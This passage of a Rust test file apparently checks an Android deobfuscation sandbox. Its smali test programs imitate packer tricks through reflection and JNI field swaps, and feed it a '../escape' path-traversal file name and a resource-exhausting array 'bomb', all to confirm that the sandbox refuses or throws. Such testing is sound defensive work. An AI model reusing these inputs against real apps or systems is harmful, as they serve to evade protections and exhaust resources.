            ("pfProcessIsolated", "()Z"),
            ("pfBinder", "()Landroid/os/IBinder;"),
            ("pfEnvironment", "()Ljava/lang/String;"),
            ("pfUuid", "()Ljava/lang/String;"),
            ("pfSecureRandom", "()I"),
            ("pfArrayMap", "()I"),
            ("pfSparseArray", "()I"),
            ("pfWeakRef", "()Ljava/lang/Object;"),
            ("pfPair", "()Landroid/util/Pair;"),
        ] {
            let mid = find_method(p, "Ltest/W16PureFold;", name, desc);
            let mut ev = Evaluator::new(EvalCx {
                program: p,
                facts: &facts,
                opts: &opts,
                lift: &lift,
            });
            let out = ev.call(
                &RootCall {
                    site: mid,
                    kind: InvokeKind::Static,
                    method: mid,
                    args: Vec::new(),
                },
                &mut Fuel::new(200_000),
            );
            assert!(
                out.result.is_err(),
                "PureFold must refuse `{name}{desc}` (zero Wave 16 leaks), got {:?}",
                out.result
            );
        }
    })
    .expect("smali test ran");
}

const W16_AUDIT_MY_APP_SMALI: &str = r".class public Ltest/W16AuditMyApp;
.super Landroid/app/Application;

.field public tag:Ljava/lang/String;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Landroid/app/Application;-><init>()V
    return-void
.end method
";

const W16_AUDIT_HARNESS_SMALI: &str = r#".class public Ltest/W16AuditHarness;
.super Ljava/lang/Object;

.method public static native nativeAuditJni(Landroid/app/Application;Ltest/W16AuditMyApp;)Ljava/lang/String;
.end method

.method public static runJniAudit()Ljava/lang/String;
    .registers 4
    invoke-static {}, Landroid/app/AppGlobals;->getInitialApplication()Landroid/app/Application;
    move-result-object v0
    new-instance v1, Ltest/W16AuditMyApp;
    invoke-direct {v1}, Ltest/W16AuditMyApp;-><init>()V
    invoke-virtual {v0}, Landroid/content/ContextWrapper;->getBaseContext()Landroid/content/Context;
    move-result-object v2
    invoke-virtual {v1, v2}, Landroid/app/Application;->attach(Landroid/content/Context;)V
    invoke-static {v0, v1}, Ltest/W16AuditHarness;->nativeAuditJni(Landroid/app/Application;Ltest/W16AuditMyApp;)Ljava/lang/String;
    move-result-object v3
    return-object v3
.end method

.method public static testSigningInfoHistory()Ljava/lang/String;
    .registers 6
    invoke-static {}, Landroid/app/AppGlobals;->getInitialApplication()Landroid/app/Application;
    move-result-object v0
    invoke-virtual {v0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;
    move-result-object v1
    invoke-virtual {v0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v2
    const/4 v3, 0x0
    invoke-virtual {v1, v2, v3}, Landroid/content/pm/PackageManager;->getPackageInfo(Ljava/lang/String;I)Landroid/content/pm/PackageInfo;
    move-result-object v1
    iget-object v2, v1, Landroid/content/pm/PackageInfo;->signingInfo:Landroid/content/pm/SigningInfo;
    invoke-virtual {v2}, Landroid/content/pm/SigningInfo;->getApkContentsSigners()[Landroid/content/pm/Signature;
    move-result-object v3
    array-length v3, v3
    invoke-virtual {v2}, Landroid/content/pm/SigningInfo;->getSigningCertificateHistory()[Landroid/content/pm/Signature;
    move-result-object v4
    if-nez v4, :has_hist
    new-instance v5, Ljava/lang/StringBuilder;
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v0, ":null"
    invoke-virtual {v5, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
    :has_hist
    array-length v4, v4
    new-instance v5, Ljava/lang/StringBuilder;
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v0, ":"
    invoke-virtual {v5, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static testDexFileLongMemoryFieldSetAndPath()Ljava/lang/String;
    .registers 12
    # 1. DexFile.getClassNameList(long) using cookie[1]
    invoke-static {}, Landroid/app/AppGlobals;->getInitialApplication()Landroid/app/Application;
    move-result-object v0
    invoke-virtual {v0}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v1
    const-string v2, "dalvik.system.BaseDexClassLoader"
    invoke-static {v2}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v2
    const-string v3, "pathList"
    invoke-virtual {v2, v3}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v2
    const/4 v4, 0x1
    invoke-virtual {v2, v4}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v2, v1}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    const-string v2, "dalvik.system.DexPathList"
    invoke-static {v2}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v2
    const-string v3, "dexElements"
    invoke-virtual {v2, v3}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v2
    invoke-virtual {v2, v4}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v2, v1}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, [Ljava/lang/Object;
    const/4 v3, 0x0
    aget-object v1, v1, v3
    const-string v2, "dalvik.system.DexPathList$Element"
    invoke-static {v2}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v2
    const-string v5, "dexFile"
    invoke-virtual {v2, v5}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v2
    invoke-virtual {v2, v4}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v2, v1}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    const-string v2, "dalvik.system.DexFile"
    invoke-static {v2}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v2
    const-string v5, "mCookie"
    invoke-virtual {v2, v5}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v2
    invoke-virtual {v2, v4}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v2, v1}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, [J
    aget-wide v6, v1, v4
    invoke-static {v6, v7}, Ldalvik/system/DexFile;->getClassNameList(J)[Ljava/lang/String;
    move-result-object v2
    array-length v2, v2
    if-gtz v2, :dex_ok
    const-string v0, "FAIL:dex_long"
    return-object v0
    :dex_ok

    # 2. MemoryInfo post-getMemoryInfo overwrite (must NOT be shadowed by stale obj_fields)
    const-string v5, "activity"
    invoke-virtual {v0, v5}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v5
    check-cast v5, Landroid/app/ActivityManager;
    new-instance v8, Landroid/app/ActivityManager$MemoryInfo;
    invoke-direct {v8}, Landroid/app/ActivityManager$MemoryInfo;-><init>()V
    invoke-virtual {v5, v8}, Landroid/app/ActivityManager;->getMemoryInfo(Landroid/app/ActivityManager$MemoryInfo;)V
    const-wide/32 v6, 0x1e240
    iput-wide v6, v8, Landroid/app/ActivityManager$MemoryInfo;->availMem:J
    iget-wide v9, v8, Landroid/app/ActivityManager$MemoryInfo;->availMem:J
    cmp-long v11, v9, v6
    if-eqz v11, :mem_ok
    const-string v0, "FAIL:meminfo_stale"
    return-object v0
    :mem_ok

    # 3. Field.setInt on reference field must throw IllegalArgumentException
    const-string v5, "android.content.ContextWrapper"
    invoke-static {v5}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v5
    const-string v11, "mBase"
    invoke-virtual {v5, v11}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v5
    invoke-virtual {v5, v4}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    :try_field_start
    const/16 v11, 0x2a
    invoke-virtual {v5, v0, v11}, Ljava/lang/reflect/Field;->setInt(Ljava/lang/Object;I)V
    const-string v0, "FAIL:setInt_no_throw"
    return-object v0
    :try_field_end
    .catch Ljava/lang/IllegalArgumentException; {:try_field_start .. :try_field_end} :field_iae
    :field_iae

    # 4. openFileOutput("../escape", 0) must throw IllegalArgumentException
    :try_path_start
    const-string v5, "../escape"
    invoke-virtual {v0, v5, v3}, Landroid/content/Context;->openFileOutput(Ljava/lang/String;I)Ljava/io/FileOutputStream;
    const-string v0, "FAIL:path_no_throw"
    return-object v0
    :try_path_end
    .catch Ljava/lang/IllegalArgumentException; {:try_path_start .. :try_path_end} :path_iae
    :path_iae

    const-string v0, "OK"
    return-object v0
.end method

.method public static testTextUtilsSplitBudget()I
    .registers 5
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "a,b,c,d,e,f,g,h,"
    const/4 v2, 0x0
    const/16 v3, 0x2001
    :loop
    if-ge v2, v3, :done
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    add-int/lit8 v2, v2, 0x1
    goto :loop
    :done
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    const-string v1, ","
    invoke-static {v0, v1}, Landroid/text/TextUtils;->split(Ljava/lang/String;Ljava/lang/String;)[Ljava/lang/String;
    move-result-object v0
    array-length v0, v0
    return v0
.end method
"#;

#[test]
fn w16_audit_jni_field_set_get_on_app_subclass_and_packer_contracts() {
    struct W16AuditJniBridge;

    impl JniBridgeHost for W16AuditJniBridge {
        fn load_library(
            &self,
            _name_or_path: &str,
            _is_path: bool,
            _vm: &mut dyn JniVmView,
        ) -> Result<(), Refusal> {
            Ok(())
        }

        fn call_native(
            &self,
            call: &NativeCall,
            vm: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            assert_eq!(call.name, "nativeAuditJni");
            let init_app = &call.args[0];
            let my_app = &call.args[1];

            // 1. Verify initial_application.mBase is a dedicated ContextImpl (not Application)
            let app_base = vm.get_field(
                "Landroid/content/ContextWrapper;",
                "mBase",
                "Landroid/content/Context;",
                false,
                Some(init_app),
            )?;
            let base_cls = vm
                .call_method(
                    "Ljava/lang/Object;",
                    "getClass",
                    "()Ljava/lang/Class;",
                    false,
                    std::slice::from_ref(&app_base),
                )?
                .expect("getClass return");
            let base_cls_name = match base_cls {
                WireValue::Class(c) => c,
                other => panic!("expected WireValue::Class for mBase.getClass(), got {other:?}"),
            };
            assert_eq!(&*base_cls_name, "Landroid/app/ContextImpl;");

            // 2. ContextImpl.mOuterContext JNI SetObjectField / GetObjectField
            vm.set_field(
                "Landroid/app/ContextImpl;",
                "mOuterContext",
                "Landroid/content/Context;",
                false,
                Some(&app_base),
                my_app,
            )?;
            let outer_after = vm.get_field(
                "Landroid/app/ContextImpl;",
                "mOuterContext",
                "Landroid/content/Context;",
                false,
                Some(&app_base),
            )?;
            assert_eq!(outer_after, *my_app);

            // 3. Program subclass MyApp extends Application: JNI GetObjectField / SetObjectField
            //    on inherited framework fields mBase and mPackageInfo
            let my_base = vm.get_field(
                "Landroid/content/ContextWrapper;",
                "mBase",
                "Landroid/content/Context;",
                false,
                Some(my_app),
            )?;
            assert_eq!(my_base, app_base);

            let my_pkg_info = vm.get_field(
                "Ltest/W16AuditMyApp;",
                "mPackageInfo",
                "Landroid/app/LoadedApk;",
                false,
                Some(my_app),
            )?;
            assert!(!matches!(my_pkg_info, WireValue::Null(_)));

            vm.set_field(
                "Ltest/W16AuditMyApp;",
                "mBase",
                "Landroid/content/Context;",
                false,
                Some(my_app),
                init_app,
            )?;
            let my_base_updated = vm.get_field(
                "Ltest/W16AuditMyApp;",
                "mBase",
                "Landroid/content/Context;",
                false,
                Some(my_app),
            )?;
            assert_eq!(my_base_updated, *init_app);

            // 4. ActivityThread.mBoundApplication JNI Get/Set
            let at = vm
                .call_method(
                    "Landroid/app/ActivityThread;",
                    "currentActivityThread",
                    "()Landroid/app/ActivityThread;",
                    true,
                    &[],
                )?
                .expect("currentActivityThread");
            let bound = vm.get_field(
                "Landroid/app/ActivityThread;",
                "mBoundApplication",
                "Landroid/app/ActivityThread$AppBindData;",
                false,
                Some(&at),
            )?;
            assert!(!matches!(bound, WireValue::Null(_)));
            vm.set_field(
                "Landroid/app/ActivityThread;",
                "mBoundApplication",
                "Landroid/app/ActivityThread$AppBindData;",
                false,
                Some(&at),
                &bound,
            )?;

            // 5. ActivityThread.sPackageManager JNI SetStaticObjectField / GetStaticObjectField
            let orig_pm = vm.get_field(
                "Landroid/app/ActivityThread;",
                "sPackageManager",
                "Landroid/content/pm/IPackageManager;",
                true,
                None,
            )?;
            assert!(!matches!(orig_pm, WireValue::Null(_)));
            let null_pm = WireValue::Null("Landroid/content/pm/IPackageManager;".into());
            vm.set_field(
                "Landroid/app/ActivityThread;",
                "sPackageManager",
                "Landroid/content/pm/IPackageManager;",
                true,
                None,
                &null_pm,
            )?;
            let cleared_pm = vm.get_field(
                "Landroid/app/ActivityThread;",
                "sPackageManager",
                "Landroid/content/pm/IPackageManager;",
                true,
                None,
            )?;
            assert!(matches!(cleared_pm, WireValue::Null(_)));
            vm.set_field(
                "Landroid/app/ActivityThread;",
                "sPackageManager",
                "Landroid/content/pm/IPackageManager;",
                true,
                None,
                &orig_pm,
            )?;

            // 6. Process.isIsolated() == false via JNI
            let isolated = vm
                .call_method("Landroid/os/Process;", "isIsolated", "()Z", true, &[])?
                .expect("Process.isIsolated");
            assert_eq!(isolated, WireValue::Boolean(false));

            Ok(Some(WireValue::String(
                "JNI_OK"
                    .encode_utf16()
                    .collect::<Vec<u16>>()
                    .into_boxed_slice(),
            )))
        }
    }

    with_smali(
        &[
            ("W16AuditMyApp.smali", W16_AUDIT_MY_APP_SMALI),
            ("W16AuditHarness.smali", W16_AUDIT_HARNESS_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);

            // Part A: JNI field get/set parity + ContextImpl mBase + Process.isIsolated
            {
                let ctx = W16ApkCtx {
                    pkg: "com.w16.audit".to_owned(),
                    certs: vec![vec![0x30, 0x82, 0x01, 0x01]],
                    apk_entries: HashMap::new(),
                    res_ids: HashMap::new(),
                };
                let bridge = W16AuditJniBridge;
                let mid = find_method(
                    p,
                    "Ltest/W16AuditHarness;",
                    "runJniAudit",
                    "()Ljava/lang/String;",
                );
                let req = SandboxRequest::new(base_req(mid, Vec::new())).with_jni_bridge(&bridge);
                let rep = eval_sandbox_report(p, &lift, None, Some(&ctx), req);
                assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
                assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), "JNI_OK");
            }

            // Part B: SigningInfo.getSigningCertificateHistory() multi-signer vs single-signer
            {
                let mid = find_method(
                    p,
                    "Ltest/W16AuditHarness;",
                    "testSigningInfoHistory",
                    "()Ljava/lang/String;",
                );
                let ctx_one = W16ApkCtx {
                    pkg: "com.w16.audit".to_owned(),
                    certs: vec![vec![0xAA, 0xBB]],
                    apk_entries: HashMap::new(),
                    res_ids: HashMap::new(),
                };
                let rep1 = eval_sandbox(p, &lift, None, Some(&ctx_one), &base_req(mid, Vec::new()));
                assert_eq!(rep1.status, EvalStatus::Returned, "{rep1:?}");
                assert_eq!(wire_text(rep1.value.as_ref().unwrap()), "1:1");

                let ctx_two = W16ApkCtx {
                    pkg: "com.w16.audit".to_owned(),
                    certs: vec![vec![0xAA, 0xBB], vec![0xCC, 0xDD]],
                    apk_entries: HashMap::new(),
                    res_ids: HashMap::new(),
                };
                let rep2 = eval_sandbox(p, &lift, None, Some(&ctx_two), &base_req(mid, Vec::new()));
                assert_eq!(rep2.status, EvalStatus::Returned, "{rep2:?}");
                assert_eq!(wire_text(rep2.value.as_ref().unwrap()), "2:null");
            }

            // Part C: DexFile.getClassNameList(long), MemoryInfo overwrite, Field.setInt IAE, openFileOutput traversal IAE
            {
                let ctx = W16ApkCtx {
                    pkg: "com.w16.audit".to_owned(),
                    certs: Vec::new(),
                    apk_entries: HashMap::new(),
                    res_ids: HashMap::new(),
                };
                let mid = find_method(
                    p,
                    "Ltest/W16AuditHarness;",
                    "testDexFileLongMemoryFieldSetAndPath",
                    "()Ljava/lang/String;",
                );
                let rep = eval_sandbox(p, &lift, None, Some(&ctx), &base_req(mid, Vec::new()));
                assert_eq!(rep.status, EvalStatus::Returned, "{rep:?}");
                assert_eq!(wire_text(rep.value.as_ref().unwrap()), "OK");
            }

            // Part D: TextUtils.split budget cap (8193 * 8 = 65544 > 65536 parts -> Budget refusal)
            {
                let ctx = W16ApkCtx {
                    pkg: "com.w16.audit".to_owned(),
                    certs: Vec::new(),
                    apk_entries: HashMap::new(),
                    res_ids: HashMap::new(),
                };
                let mid = find_method(
                    p,
                    "Ltest/W16AuditHarness;",
                    "testTextUtilsSplitBudget",
                    "()I",
                );
                let mut req = base_req(mid, Vec::new());
                req.max_fuel = 5_000_000;
                let rep = eval_sandbox(p, &lift, None, Some(&ctx), &req);
                assert_eq!(rep.status, EvalStatus::Refused, "{rep:?}");
                assert!(
                    rep.refusal
                        .as_deref()
                        .is_some_and(|r| r.contains("TextUtils.split") || r.contains("budget")),
                    "expected TextUtils.split budget refusal, got {:?}",
                    rep.refusal
                );
            }
        },
    )
    .expect("smali test ran");
}

#[test]
fn reflect_array_intrinsics_and_streams_never_reach_the_helper_session() {
    /// Refuses every call: a stream that crossed to the helper would fail the test.
    struct RefusingSession;
    impl JdkSession for RefusingSession {
        fn open_session(&self) -> Result<u64, JdkFailure> {
            Ok(1)
        }
        fn call(&self, _session: u64, req: &SessionCall) -> Result<SessionReply, JdkFailure> {
            Ok(SessionReply::Refused(
                format!("{} crossed", req.member.class).into(),
            ))
        }
        fn close_session(&self, _session: u64) -> Result<(), JdkFailure> {
            Ok(())
        }
    }

    let smali = r#"
.class public Ltest/ReflectArrayAndStream;
.super Ljava/lang/Object;

.method public static testArrayOps()Ljava/lang/String;
    .registers 6
    const-class v0, Ljava/lang/String;
    const/4 v1, 0x3
    invoke-static {v0, v1}, Ljava/lang/reflect/Array;->newInstance(Ljava/lang/Class;I)Ljava/lang/Object;
    move-result-object v2
    const/4 v3, 0x1
    const-string v4, "ok"
    invoke-static {v2, v3, v4}, Ljava/lang/reflect/Array;->set(Ljava/lang/Object;ILjava/lang/Object;)V
    invoke-static {v2, v3}, Ljava/lang/reflect/Array;->get(Ljava/lang/Object;I)Ljava/lang/Object;
    move-result-object v4
    check-cast v4, Ljava/lang/String;
    invoke-static {v2}, Ljava/lang/reflect/Array;->getLength(Ljava/lang/Object;)I
    move-result v3

    sget-object v0, Ljava/lang/Integer;->TYPE:Ljava/lang/Class;
    const/4 v1, 0x2
    new-array v5, v1, [I
    const/4 v1, 0x0
    const/4 v2, 0x2
    aput v2, v5, v1
    const/4 v1, 0x1
    const/4 v2, 0x4
    aput v2, v5, v1
    invoke-static {v0, v5}, Ljava/lang/reflect/Array;->newInstance(Ljava/lang/Class;[I)Ljava/lang/Object;
    move-result-object v5
    invoke-static {v5}, Ljava/lang/reflect/Array;->getLength(Ljava/lang/Object;)I
    move-result v1

    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v2, ":"
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static testVoidArrayThrows()Ljava/lang/String;
    .registers 3
    :try_start
    sget-object v0, Ljava/lang/Void;->TYPE:Ljava/lang/Class;
    const/4 v1, 0x1
    invoke-static {v0, v1}, Ljava/lang/reflect/Array;->newInstance(Ljava/lang/Class;I)Ljava/lang/Object;
    const-string v0, "no"
    return-object v0
    :try_end
    .catch Ljava/lang/IllegalArgumentException; {:try_start .. :try_end} :catch
    :catch
    move-exception v0
    const-string v0, "caught-iae"
    return-object v0
.end method

.method public static testStreamsStayLocal()V
    .registers 5
    const/4 v0, 0x4
    new-array v1, v0, [B
    new-instance v2, Ljava/io/ByteArrayInputStream;
    invoke-direct {v2, v1}, Ljava/io/ByteArrayInputStream;-><init>([B)V
    new-instance v4, Ljava/util/zip/GZIPInputStream;
    invoke-direct {v4, v2}, Ljava/util/zip/GZIPInputStream;-><init>(Ljava/io/InputStream;)V
    new-instance v3, Ljava/io/DataInputStream;
    invoke-direct {v3, v4}, Ljava/io/DataInputStream;-><init>(Ljava/io/InputStream;)V
    invoke-virtual {v3, v1}, Ljava/io/DataInputStream;->readFully([B)V
    return-void
.end method
"#;

    with_smali(&[("ReflectArrayAndStream.smali", smali)], |p| {
        let lift = lift_fn(p);
        let mid1 = find_method(
            p,
            "Ltest/ReflectArrayAndStream;",
            "testArrayOps",
            "()Ljava/lang/String;",
        );
        let rep1 = eval_sandbox(p, &lift, None, None, &base_req(mid1, Vec::new()));
        assert_eq!(rep1.status, EvalStatus::Returned, "{rep1:?}");
        assert_eq!(rep1.value, Some(WireValue::string("ok:3:2")));

        let mid2 = find_method(
            p,
            "Ltest/ReflectArrayAndStream;",
            "testVoidArrayThrows",
            "()Ljava/lang/String;",
        );
        let rep2 = eval_sandbox(p, &lift, None, None, &base_req(mid2, Vec::new()));
        assert_eq!(rep2.status, EvalStatus::Returned, "{rep2:?}");
        assert_eq!(rep2.value, Some(WireValue::string("caught-iae")));

        let mid3 = find_method(
            p,
            "Ltest/ReflectArrayAndStream;",
            "testStreamsStayLocal",
            "()V",
        );
        let mut req3 = base_req(mid3, Vec::new());
        req3.use_jdk_helper = true;
        let rep3 = eval_sandbox(p, &lift, Some(&RefusingSession), None, &req3);
        assert_eq!(rep3.status, EvalStatus::Threw, "{rep3:?}");
        assert_eq!(
            (rep3.threw_class.as_deref(), rep3.threw_message.as_deref()),
            (
                Some("Ljava/util/zip/ZipException;"),
                Some("Not in GZIP format")
            )
        );
    })
    .expect("smali test ran");
}

#[test]
fn pure_rust_data_input_stream_unseeded_random_device_ranges_and_superclass_mocks() {
    let smali = r#"
.class public Ltest/WiseFixes;
.super Ljava/lang/Object;

.method public static testPureDataInputStream()Ljava/lang/String;
    .registers 12
    # Payload: int(0x01020304), short(-2), unsignedShort(0xCAFE), bool(1), byte(-5), utf("hi"), 2 raw bytes (0x41, 0x42)
    const/16 v0, 0x10
    new-array v1, v0, [B
    fill-array-data v1, :payload
    new-instance v2, Ljava/io/ByteArrayInputStream;
    invoke-direct {v2, v1}, Ljava/io/ByteArrayInputStream;-><init>([B)V
    new-instance v3, Ljava/io/BufferedInputStream;
    invoke-direct {v3, v2}, Ljava/io/BufferedInputStream;-><init>(Ljava/io/InputStream;)V
    new-instance v4, Ljava/io/DataInputStream;
    invoke-direct {v4, v3}, Ljava/io/DataInputStream;-><init>(Ljava/io/InputStream;)V

    invoke-virtual {v4}, Ljava/io/DataInputStream;->readInt()I
    move-result v5
    invoke-virtual {v4}, Ljava/io/DataInputStream;->readShort()S
    move-result v6
    invoke-virtual {v4}, Ljava/io/DataInputStream;->readUnsignedShort()I
    move-result v7
    invoke-virtual {v4}, Ljava/io/DataInputStream;->readBoolean()Z
    move-result v8
    invoke-virtual {v4}, Ljava/io/DataInputStream;->readByte()B
    move-result v9
    invoke-virtual {v4}, Ljava/io/DataInputStream;->readUTF()Ljava/lang/String;
    move-result-object v10
    const/4 v0, 0x2
    new-array v11, v0, [B
    invoke-virtual {v4, v11}, Ljava/io/DataInputStream;->readFully([B)V
    new-instance v0, Ljava/lang/String;
    invoke-direct {v0, v11}, Ljava/lang/String;-><init>([B)V

    new-instance v2, Ljava/lang/StringBuilder;
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v3, ":"
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v6}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v8}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v9}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0

    :payload
    .array-data 1
        0x01t 0x02t 0x03t 0x04t
        -0x01t -0x02t
        -0x36t -0x02t
        0x01t
        -0x05t
        0x00t 0x02t 0x68t 0x69t
        0x41t 0x42t
    .end array-data
.end method

.method public static testUnseededRandomAndDeviceRanges()I
    .registers 5
    new-instance v0, Ljava/util/Random;
    invoke-direct {v0}, Ljava/util/Random;-><init>()V
    const/16 v1, 0x64
    invoke-virtual {v0, v1}, Ljava/util/Random;->nextInt(I)I
    move-result v1

    invoke-static {}, Landroid/view/ViewConfiguration;->getMaximumFlingVelocity()I
    move-result v2
    invoke-static {}, Landroid/view/ViewConfiguration;->getLongPressTimeout()I
    move-result v3
    invoke-static {}, Landroid/view/KeyEvent;->getMaxKeyCode()I
    move-result v4

    add-int/2addr v2, v3
    add-int/2addr v2, v4
    # v1 in [0, 99], v2 = 8000 + 400 + 316 = 8716 -> return 8716 if v1 >= 0
    if-ltz v1, :bad
    return v2
    :bad
    const/4 v0, -0x1
    return v0
.end method

.method public static testSuperclassMock()I
    .registers 4
    const/4 v0, 0x2
    new-array v1, v0, [B
    new-instance v2, Ljava/io/ByteArrayInputStream;
    invoke-direct {v2, v1}, Ljava/io/ByteArrayInputStream;-><init>([B)V
    new-instance v3, Ljava/io/DataInputStream;
    invoke-direct {v3, v2}, Ljava/io/DataInputStream;-><init>(Ljava/io/InputStream;)V
    invoke-virtual {v3}, Ljava/io/DataInputStream;->available()I
    move-result v0
    return v0
.end method

.method public static testStaticArgNotReceiver(Ljava/lang/String;)I
    .registers 2
    invoke-virtual {p0}, Ljava/lang/String;->length()I
    move-result v0
    return v0
.end method

.method public static testMultiDimBomb()V
    .registers 4
    sget-object v0, Ljava/lang/Integer;->TYPE:Ljava/lang/Class;
    const/4 v1, 0x3
    new-array v2, v1, [I
    const/16 v3, 0x3e8
    const/4 v1, 0x0
    aput v3, v2, v1
    const/4 v1, 0x1
    aput v3, v2, v1
    const/4 v1, 0x2
    aput v3, v2, v1
    invoke-static {v0, v2}, Ljava/lang/reflect/Array;->newInstance(Ljava/lang/Class;[I)Ljava/lang/Object;
    return-void
.end method
"#;

    with_smali(&[("WiseFixes.smali", smali)], |p| {
        let lift = lift_fn(p);

        // 1. Pure-Rust DataInputStream without JDK helper
        let mid1 = find_method(
            p,
            "Ltest/WiseFixes;",
            "testPureDataInputStream",
            "()Ljava/lang/String;",
        );
        let rep1 = eval_sandbox(p, &lift, None, None, &base_req(mid1, Vec::new()));
        assert_eq!(rep1.status, EvalStatus::Returned, "{rep1:?}");
        assert_eq!(
            rep1.value,
            Some(WireValue::string("16909060:-2:51966:true:-5:hi:AB"))
        );

        // 2. Unseeded Random() + DeviceRange getters succeed in Sandbox (pixel8pro = API 34)
        let mid2 = find_method(
            p,
            "Ltest/WiseFixes;",
            "testUnseededRandomAndDeviceRanges",
            "()I",
        );
        let rep2 = eval_sandbox(p, &lift, None, None, &base_req(mid2, Vec::new()));
        assert_eq!(rep2.status, EvalStatus::Returned, "{rep2:?}");
        assert_eq!(rep2.value, Some(WireValue::Int(8_716)));

        // 2b. Verify EvalMode::PureFold STILL refuses unseeded Random() and DeviceRange!
        let facts = EvalFacts::new();
        let opts = DeobfOptions::default();
        let mut ev = Evaluator::new(EvalCx {
            program: p,
